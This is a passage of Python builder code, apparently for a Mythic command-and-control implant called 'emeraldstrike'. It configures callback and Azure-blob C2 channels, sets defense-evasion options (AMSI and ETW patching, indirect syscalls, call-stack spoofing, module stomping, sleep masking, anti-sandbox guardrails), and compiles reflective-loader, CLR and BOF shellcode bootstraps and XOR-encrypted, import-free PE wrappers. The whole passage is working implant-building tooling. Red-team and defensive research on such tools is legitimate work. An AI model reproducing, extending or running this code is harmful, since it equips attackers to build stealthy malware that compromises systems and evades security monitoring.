            host=c2_params.get("callback_host", ""),
            port=int(c2_params.get("callback_port", 80)),
            use_ssl="https" in c2_params.get("callback_host", ""),
            headers=[ua] if ua else [],
            get_uri=c2_params.get("get_uri", "index"),
            post_uri=c2_params.get("post_uri", "data"),
            query_param=c2_params.get("query_path_name", "q"),
            proxy_host=c2_params.get("proxy_host", ""),
            proxy_port=int(c2_params.get("proxy_port", 8080)),
            proxy_user=c2_params.get("proxy_user", ""),
            proxy_pass=c2_params.get("proxy_pass", ""),
            smb_pipename=c2_params.get("pipename", ""),
            azure_endpoint=blob_provision["host"] if blob_provision else "",
            azure_container=blob_provision["container_name"] if blob_provision else "",
            azure_sas=blob_provision["sas_token"] if blob_provision else "",
            interval_s=int(c2_params.get("callback_interval", 10)),
            jitter_pct=int(c2_params.get("callback_jitter", 23)),
            pre_sleep=(lambda v: int(v) if str(v).isdigit() else 0)(param("pre_sleep_seconds", "0")),
            commands=[c for c in selected_cmds],
            injection_technique=param("injection_technique", "crt"),
            sleep_mask=param("sleep_mask", "default"),
            evasion=esbuild.EvasionFlags(
                amsi=param("patch_amsi", True),
                etw=param("patch_etw", True),
                cleanup=param("cleanup", True),
                hellshall=param("indirect_syscalls", True),
                indirect_syscalls=param("indirect_syscalls", True),
                callstack_spoof=(spoof_mode != "none"),
                module_stomp=module_stomp,
                module_overload=param("module_overload", False),
                module_shift=param("module_shift", False),
                beacon_gate=param("beacon_gate", True),
                stomppe=param("stomppe", True),
                obfuscate=param("obfuscate", False),
                userwx=param("userwx", False),
                smartinject=param("smartinject", True),
                hash_resolution=param("hash_resolution", "dynamic"),
                http_library=param("http_library", "wininet"),
                spoof_mode=spoof_mode,
                spoof_module=param("callstack_spoof_module", ""),
                guardrail_pre_sleep=param("guardrail_pre_sleep", False),
                guardrail_computational_delay=param("guardrail_computational_delay", False),
                guardrail_anti_debug=param("guardrail_anti_debug", False),
                guardrail_domain_joined=param("guardrail_domain_joined", False),
                guardrail_anti_sandbox=param("guardrail_anti_sandbox", False),
                guardrail_anti_emulation=param("guardrail_anti_emulation", False),
            ),
            debug=param("debug", False),
            loader_type=loader_type,
            sleepmask_coff_define=sleepmask_coff_define,
            clr_bootstrap_define=clr_bootstrap_define,
            bof_bootstrap_define=bof_bootstrap_define,
        )

    async def _provision_azure_blob(self, c2_params: dict) -> dict:
        """Ask the azure_blob C2 profile to create this payload's container and
        mint a container-scoped SAS. Raises on failure so the build errors out
        instead of shipping an agent that can never reach its container."""
        killdate = c2_params.get("killdate") or None
        if killdate:
            killdate = str(killdate).split(" ")[0]
            try:
                datetime.strptime(killdate, "%Y-%m-%d")
            except ValueError:
                killdate = None
        if not killdate:
            # The SAS must outlive the payload; default 28 days like the C2
            # profile's own killdate parameter default.
            killdate = (datetime.utcnow() + timedelta(days=28)).strftime("%Y-%m-%d")

        cfg = await SendMythicRPCOtherServiceRPC(MythicRPCOtherServiceRPCMessage(
            ServiceName="azure_blob",
            ServiceRPCFunction="generate_config",
            ServiceRPCFunctionArguments={
                "killdate": killdate,
                "payload_uuid": self.uuid,
            },
        ))
        if not cfg.Success:
            raise Exception(f"Azure container provisioning failed: {cfg.Error}")

        res = cfg.Result
        endpoint = res.get("blob_endpoint", "")
        # The agent wants a bare hostname for InternetConnectA/WinHttpConnect.
        host = endpoint.split("://", 1)[1] if "://" in endpoint else endpoint
        return {
            "host": host,
            "container_name": res["container_name"],
            "sas_token": res["sas_token"].lstrip("?"),
        }

    async def _wrap_in_pe(self, shellcode, output_type, arch, build_path, debug=False):
        """Wrap shellcode (RDI blob or UDRL kit output) in a zero-RWX PE.

        The wrapper stub source comes from esbuild.build_wrapper_c: RW
        allocation -> memcpy_ -> XOR decrypt -> VirtualProtect to
        PAGE_EXECUTE_READ -> jump. Never RWX - the RDI blob never writes its
        own pages (agent data lives in the mapped DLL image the bootstrap
        allocates separately). Per-build randomization (XOR key, layout pad)
        and the djb2-hashed import-free resolver live in the shared
        generator; the UDRL kit stays completely untouched - any
        template-compatible kit works without modification."""
        loader_code = esbuild.build_wrapper_c(shellcode, output_type)

        stamped_path = os.path.join(build_path, "loader.c")
        with open(stamped_path, "w") as f:
            f.write(loader_code)

        if arch == "x64":
            cc = "x86_64-w64-mingw32-gcc"
        else:
            cc = "i686-w64-mingw32-gcc"

        ext = "dll" if output_type == "dll" else "exe"
        out_path = os.path.join(build_path, f"emeraldstrike.{ext}")

        # exe: import-free (no -lkernel32, no IAT at all - PEB-walk resolver).
        # dll: keeps the IAT (a shared object must bind through one) plus the
        # explicit entry point.
        if output_type == "dll":
            cmd = [cc, stamped_path, "-o", out_path, "-s", "-Os", "-w",
                   "-nostdlib", "-fno-ident", "-fno-asynchronous-unwind-tables",
                   "-fno-builtin", "-fcf-protection=none",
                   "-Wl,--strip-all,--no-insert-timestamp",
                   "-lkernel32", "-shared"]
        else:
            cmd = [cc, stamped_path, "-o", out_path, "-s", "-Os", "-w",
                   "-nostdlib", "-fno-ident", "-fno-asynchronous-unwind-tables",
                   "-fno-builtin", "-fcf-protection=none",
                   "-Wl,--strip-all,--no-insert-timestamp,-e,mainCRTStartup"]
            if not debug:
                cmd.append("-mwindows")

        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 120, "loader compile")
        if proc.returncode != 0:
            logger.error(f"PE wrap failed: {stderr.decode(errors='replace')}")
            return None

        with open(out_path, "rb") as f:
            return f.read()

    async def _build_rdi_bootstrap(self, arch, build_path):
        """Compile the RDI stage-0 bootstrap into raw PIC shellcode.

        Follows the _build_clr_bootstrap pattern, but for the stage-0 loader:
        compile src/loader/rdi_main.cc, assemble src/loader/rdi_entry.asm
        (nasm -f win64), link both at image base 0 with scripts/linker_rdi.ld
        and entry _rdi_entry, then objcopy --dump-section .text.

        The linker script places _rdi_stage_end at the last byte of the dump
        - exactly where esbuild.assemble_rdi appends the descriptor."""
        if arch != "x64":
            logger.error("RDI bootstrap requires x64 (rdi_entry.asm is win64 nasm)")
            return None

        src = os.path.join(build_path, "src", "loader", "rdi_main.cc")
        asm = os.path.join(build_path, "src", "loader", "rdi_entry.asm")
        ld = os.path.join(build_path, "scripts", "linker_rdi.ld")
        missing = [p for p in (src, asm, ld) if not os.path.exists(p)]
        if missing:
            # The bootstrap (src/loader/, scripts/linker_rdi.ld) is owned by
            # the W1 workstream and may not have landed yet. Fail cleanly and
            # point at the dll artifact, which needs no bootstrap.
            raise Exception(
                "RDI bootstrap not built yet: missing "
                + ", ".join(os.path.relpath(p, build_path) for p in missing)
                + ". The reflective shellcode artifact needs the stage-0 "
                "bootstrap; build output_type=dll until the W1 bootstrap "
                "sources land."
            )

        os.makedirs(os.path.join(build_path, "bin", "obj"), exist_ok=True)
        obj_main = os.path.join(build_path, "bin", "obj", f"rdi_main.{arch}.obj")
        obj_entry = os.path.join(build_path, "bin", "obj", f"rdi_entry.{arch}.obj")
        exe = os.path.join(build_path, "bin", "obj", f"emeraldstrike.rdi.{arch}.exe")
        bin_out = os.path.join(build_path, "bin", f"emeraldstrike.rdi.{arch}.bin")

        # Find sysroot for cross-compilation headers (same logic as Makefile)
        sysroot_flags = []
        for candidate in ["/usr/x86_64-w64-mingw32", "/usr/i686-w64-mingw32",
                          "C:/msys64/mingw64", "C:/msys64/mingw32"]:
            if os.path.isdir(candidate):
                sysroot_flags = [f"--sysroot={candidate}"]
                break

        # 1. Compile rdi_main.cc to a PIC object (same flag set as the CLR
        #    bootstrap stubs).
        compile_cmd = [
            "clang", "-target", "x86_64-w64-mingw32", src, "-o", obj_main, "-c",
            "-Os", "-nostdlib", "-fno-asynchronous-unwind-tables",
            "-fno-ident", "-fno-builtin", "-s", "-w", "-std=c++20",
            "-fno-exceptions", "-fno-stack-protector",
            "-fno-function-sections", "-fno-zero-initialized-in-bss",
            "-fpack-struct=8", "-mno-sse",
            # NOTE: no -masm=intel here - rdi_main.cc uses AT&T inline asm
            # (PEB read via gs:0x60, pattern proven in _wrap_in_pe) and will
            # not assemble under Intel mode.
            "-fms-extensions", "-fno-jump-tables",
            f"-I{os.path.join(build_path, 'include')}",
        ] + sysroot_flags

        proc = await asyncio.create_subprocess_exec(
            *compile_cmd,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 60, "RDI main compile")
        if proc.returncode != 0:
            logger.warning(f"RDI main compile failed: {stderr.decode(errors='replace')}")
            return None

        # 2. Assemble the stage-0 entry stub.
        proc = await asyncio.create_subprocess_exec(
            "nasm", "-f", "win64", asm, "-o", obj_entry,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 60, "RDI entry assemble")
        if proc.returncode != 0:
            logger.warning(f"RDI entry assembly failed: {stderr.decode(errors='replace')}")
            return None

        # 3. Link both at image base 0 with the RDI linker script.
        link_cmd = [
            "clang", "-target", "x86_64-w64-mingw32",
            obj_main, obj_entry, "-o", exe,
            "-nostdlib",
            "-Wl,-Tscripts/linker_rdi.ld,--image-base,0,-e,_rdi_entry,-s",
        ] + sysroot_flags

        proc = await asyncio.create_subprocess_exec(
            *link_cmd,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 60, "RDI bootstrap link")
        if proc.returncode != 0:
            logger.warning(f"RDI bootstrap link failed: {stderr.decode(errors='replace')}")
            return None

        # 4. Extract .text as the raw PIC bootstrap.
        proc2 = await asyncio.create_subprocess_exec(
            "objcopy", "--dump-section", f".text={bin_out}", exe,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout2, stderr2 = await _run_with_timeout(proc2, 30, "RDI bootstrap extract")
        if proc2.returncode != 0 or not os.path.exists(bin_out):
            logger.warning(f"RDI bootstrap .text extraction failed: {stderr2.decode(errors='replace')}")
            return None

        with open(bin_out, "rb") as f:
            data = f.read()

        if len(data) < 256:
            logger.error(f"RDI bootstrap too small ({len(data)} bytes), likely broken")
            return None

        logger.info(f"RDI bootstrap built: {len(data)} bytes")
        return data

    async def _build_clr_bootstrap(self, arch, build_path):
        """Compile clr_bootstrap.cc into raw PIC shellcode for fork-and-run."""
        src = os.path.join(build_path, "src", "evasion", "clr_bootstrap.cc")
        if not os.path.exists(src):
            logger.info("clr_bootstrap.cc not found, skipping")
            return None

        os.makedirs(os.path.join(build_path, "bin", "obj"), exist_ok=True)
        obj = os.path.join(build_path, "bin", "obj", f"clr_bootstrap.{arch}.exe")
        bin_out = os.path.join(build_path, "bin", f"clr_bootstrap.{arch}.bin")

        if arch == "x64":
            cc_parts = ["clang", "-target", "x86_64-w64-mingw32"]
        else:
            cc_parts = ["clang", "-target", "i686-w64-mingw32"]

        # Find sysroot for cross-compilation headers (same logic as Makefile)
        sysroot_flags = []
        for candidate in ["/usr/x86_64-w64-mingw32", "/usr/i686-w64-mingw32",
                          "C:/msys64/mingw64", "C:/msys64/mingw32"]:
            if os.path.isdir(candidate):
                sysroot_flags = [f"--sysroot={candidate}"]
                break

        compile_cmd = cc_parts + [
            src, "-o", obj,
            "-Os", "-nostdlib", "-fno-asynchronous-unwind-tables",
            "-fno-ident", "-fno-builtin", "-s", "-w", "-std=c++20",
            "-fno-exceptions", "-fno-stack-protector",
            "-fno-function-sections", "-fno-zero-initialized-in-bss",
            "-fpack-struct=8", "-mno-sse", "-masm=intel",
            "-fms-extensions", "-fno-jump-tables",
            f"-I{os.path.join(build_path, 'include')}",
            "-e", "_clr_entry" if arch == "x86" else "clr_entry",
            "-Wl,-s,--strip-all,--enable-stdcall-fixup",
        ] + sysroot_flags

        proc = await asyncio.create_subprocess_exec(
            *compile_cmd,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 60, "CLR bootstrap compile")
        if proc.returncode != 0:
            logger.warning(f"CLR bootstrap compile failed: {stderr.decode(errors='replace')}")
            return None

        # Extract .text section as raw PIC shellcode
        proc2 = await asyncio.create_subprocess_exec(
            "objcopy", "--dump-section", f".text={bin_out}", obj,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout2, stderr2 = await _run_with_timeout(proc2, 30, "CLR bootstrap extract")
        if proc2.returncode != 0 or not os.path.exists(bin_out):
            logger.warning(f"CLR bootstrap .text extraction failed: {stderr2.decode(errors='replace')}")
            return None

        with open(bin_out, "rb") as f:
            data = f.read()

        if len(data) < 32:
            logger.warning(f"CLR bootstrap too small ({len(data)} bytes), likely broken")
            return None

        return data

    async def _build_bof_bootstrap(self, arch, build_path):
        """Compile bof_bootstrap.cc into raw PIC shellcode for fork-and-run BOF execution."""
        src = os.path.join(build_path, "src", "evasion", "bof_bootstrap.cc")
        if not os.path.exists(src):
            logger.info("bof_bootstrap.cc not found, skipping")
            return None

        os.makedirs(os.path.join(build_path, "bin", "obj"), exist_ok=True)
        obj = os.path.join(build_path, "bin", "obj", f"bof_bootstrap.{arch}.exe")
        bin_out = os.path.join(build_path, "bin", f"bof_bootstrap.{arch}.bin")

        if arch == "x64":
            cc_parts = ["clang", "-target", "x86_64-w64-mingw32"]
        else:
            cc_parts = ["clang", "-target", "i686-w64-mingw32"]

        sysroot_flags = []
        for candidate in ["/usr/x86_64-w64-mingw32", "/usr/i686-w64-mingw32",
                          "C:/msys64/mingw64", "C:/msys64/mingw32"]:
            if os.path.isdir(candidate):
                sysroot_flags = [f"--sysroot={candidate}"]
                break

        compile_cmd = cc_parts + [
            src, "-o", obj,
            "-Os", "-nostdlib", "-fno-asynchronous-unwind-tables",
            "-fno-ident", "-fno-builtin", "-s", "-w", "-std=c++20",
            "-fno-exceptions", "-fno-stack-protector",
            "-fno-function-sections", "-fno-zero-initialized-in-bss",
            "-fpack-struct=8", "-mno-sse", "-masm=intel",
            "-fms-extensions", "-fno-jump-tables",
            f"-I{os.path.join(build_path, 'include')}",
            "-e", "_bof_entry" if arch == "x86" else "bof_entry",
            "-Wl,-s,--strip-all,--enable-stdcall-fixup",
        ] + sysroot_flags

        proc = await asyncio.create_subprocess_exec(
            *compile_cmd,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await _run_with_timeout(proc, 60, "BOF bootstrap compile")
        if proc.returncode != 0:
            logger.warning(f"BOF bootstrap compile failed: {stderr.decode(errors='replace')}")
            return None

        proc2 = await asyncio.create_subprocess_exec(
            "objcopy", "--dump-section", f".text={bin_out}", obj,
            cwd=build_path, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout2, stderr2 = await _run_with_timeout(proc2, 30, "BOF bootstrap extract")
        if proc2.returncode != 0 or not os.path.exists(bin_out):
            logger.warning(f"BOF bootstrap .text extraction failed: {stderr2.decode(errors='replace')}")
            return None

        with open(bin_out, "rb") as f:
            data = f.read()

        if len(data) < 64:
            logger.warning(f"BOF bootstrap too small ({len(data)} bytes), likely broken")
            return None

        return data

    async def _extract_udrl_kit(self, build_path):
        """Extract UDRL kit ZIP and return (kit_root, loader_dir, mask_dir)."""
        kit_dir = os.path.join(build_path, "udrl_vs")
        os.makedirs(kit_dir, exist_ok=True)

        vs_file_id = self.get_parameter("udrl_vs_file")
        if not vs_file_id:
            logger.error("UDRL-VS requires an uploaded kit ZIP")
            return None, None, None

        zip_content = None
        if os.path.isfile(vs_file_id):
            logger.info(f"Reading UDRL kit from local path: {vs_file_id}")
            with open(vs_file_id, "rb") as f:
                zip_content = f.read()
        else:
            vs_resp = await SendMythicRPCFileGetContent(MythicRPCFileGetContentMessage(
                AgentFileID=vs_file_id,
            ))
            if not vs_resp.Success:
                logger.error(f"Failed to fetch UDRL-VS kit: {vs_resp.Error}")
                return None, None, None
            zip_content = vs_resp.Content

        zip_buf = io.BytesIO(zip_content)
        with zipfile.ZipFile(zip_buf, 'r') as z:
            z.extractall(kit_dir)

        # Fix execute permissions on scripts after extraction
        for root, dirs, files in os.walk(kit_dir):
            for f in files:
                if f.endswith('.py') or f.endswith('.sh'):
                    os.chmod(os.path.join(root, f), 0o755)

        kit_root = kit_dir
        loader_dir = os.path.join(kit_dir, "loader")
        if not os.path.isdir(loader_dir):
            for entry in os.listdir(kit_dir):
                candidate = os.path.join(kit_dir, entry, "loader")
                if os.path.isdir(candidate):
                    loader_dir = candidate
                    kit_root = os.path.join(kit_dir, entry)
                    break

        if not os.path.isdir(loader_dir):
            logger.error("No loader/ directory found in UDRL kit")
            return None, None, None

        mask_dir = os.path.join(kit_root, "mask")
        if not os.path.isdir(mask_dir):
            mask_dir = None

        return kit_root, loader_dir, mask_dir

    async def _build_sleepmask_coff(self, arch, build_path):
        """Build sleepmask COFF from the UDRL kit and return the .o bytes."""
        kit_root, loader_dir, mask_dir = await self._extract_udrl_kit(build_path)
        if not mask_dir:
            logger.warning("No mask/ directory in UDRL kit - skipping sleepmask")
            return None

        os.makedirs(os.path.join(mask_dir, "dist"), exist_ok=True)

        is_debug = self.get_parameter("debug")
        make_target = "debug" if is_debug else "all"
        make_proc = await asyncio.create_subprocess_exec(
            "make", make_target,
            cwd=mask_dir, env=_make_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        make_stdout, make_stderr = await _run_with_timeout(make_proc, 120, "sleepmask compile")
        if make_proc.returncode != 0:
            logger.error(f"Sleepmask compile failed:\n{make_stdout.decode(errors='replace')}\n{make_stderr.decode(errors='replace')}")
            return None

        # Look for the output COFF: dist/sleepmask.x64.o
        dist_dir = os.path.join(mask_dir, "dist")
        mask_coff = None
        for f in os.listdir(dist_dir):
            if f.endswith(f".{arch}.o") or f.endswith(".o"):
                mask_coff = os.path.join(dist_dir, f)
                break

        if not mask_coff:
            logger.error(f"Sleepmask produced no .o in {dist_dir}")
            return None

        with open(mask_coff, "rb") as f:
            return f.read()

    async def _resolve_udrl_kit_bin(self, arch):
        """Resolve the UDRL kit loader bin for the shellcode artifact.

        The udrl-vs blob is `kit bin || dll` per the CS BEACON_RDLL_GENERATE
        contract: the loader shellcode comes first and the agent PE is
        appended at the loader's end; the kit locates the PE purely
        positionally (StRipStart/StRipEnd), so there is NO egg or padding.

        Sources, in order:
          1. the `udrl_kit` Mythic file parameter (a prebuilt loader .bin,
             the ST11 kit's loader/bin/udrl.x64.bin shape),
          2. the tree default `<agent_code>/loader/bin/udrl.x64.bin`
             (drop the ST11 loader bin there to use it without uploading).

        A missing kit raises a clean builder error naming the parameter.
        """
        # 1. The udrl_kit file parameter (agent file id or a local path when
        #    running outside a full Mythic container, e.g. the dev harness).
        kit_file_id = None
        try:
            kit_file_id = self.get_parameter("udrl_kit")
        except Exception:
            kit_file_id = None

        if kit_file_id:
            if os.path.isfile(kit_file_id):
                with open(kit_file_id, "rb") as f:
                    data = f.read()
                logger.info(f"UDRL kit bin from local path: {kit_file_id} ({len(data)} bytes)")
                return data
            kit_resp = await SendMythicRPCFileGetContent(MythicRPCFileGetContentMessage(
                AgentFileID=kit_file_id,
            ))
            if not kit_resp.Success:
                raise Exception(f"Failed to fetch udrl_kit file: {kit_resp.Error}")
            if not kit_resp.Content:
                raise Exception("udrl_kit file parameter is set but empty")
            logger.info(f"UDRL kit bin from file parameter: {len(kit_resp.Content)} bytes")
            return kit_resp.Content

        # 2. Tree default (ST11 loader/bin/udrl.x64.bin shape).
        default_bin = os.path.join(str(self.agent_code_path), "loader", "bin",
                                   f"udrl.{arch}.bin")
        if os.path.isfile(default_bin):
            with open(default_bin, "rb") as f:
                data = f.read()
            logger.info(f"UDRL kit bin from tree default: {default_bin} ({len(data)} bytes)")
            return data

        raise Exception(
            "udrl-vs loader requires a kit bin: upload one via the 'udrl_kit' "
            "file parameter or place the kit loader at "
            f"agent_code/loader/bin/udrl.{arch}.bin (ST11 loader/bin shape)"
        )

    def _wrap_shellcode_in_dll_stub(self, shellcode, arch):
        import subprocess
        import tempfile as tf

        sc_hex = ", ".join(f"0x{b:02x}" for b in shellcode)
        dll_src = f"""
#include <windows.h>
__attribute__((section(".text$Z")))
static unsigned char _payload[] = {{ {sc_hex} }};
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {{ return TRUE; }}
"""
        with tf.TemporaryDirectory() as td:
            src_path = os.path.join(td, "stub.c")
            out_path = os.path.join(td, "stub.dll")
            with open(src_path, "w") as f:
                f.write(dll_src)

            cc = "x86_64-w64-mingw32-gcc" if arch == "x64" else "i686-w64-mingw32-gcc"
            result = subprocess.run(
                [cc, src_path, "-o", out_path, "-shared", "-s", "-Os",
                 "-fno-ident", "-nostdlib", "-lkernel32",
                 "-Wl,--strip-all,--no-insert-timestamp"],
                capture_output=True, timeout=30,
            )
            if result.returncode != 0:
                raise RuntimeError(f"DLL stub compile failed: {result.stderr.decode(errors='replace')}")

            with open(out_path, "rb") as f:
                return f.read()
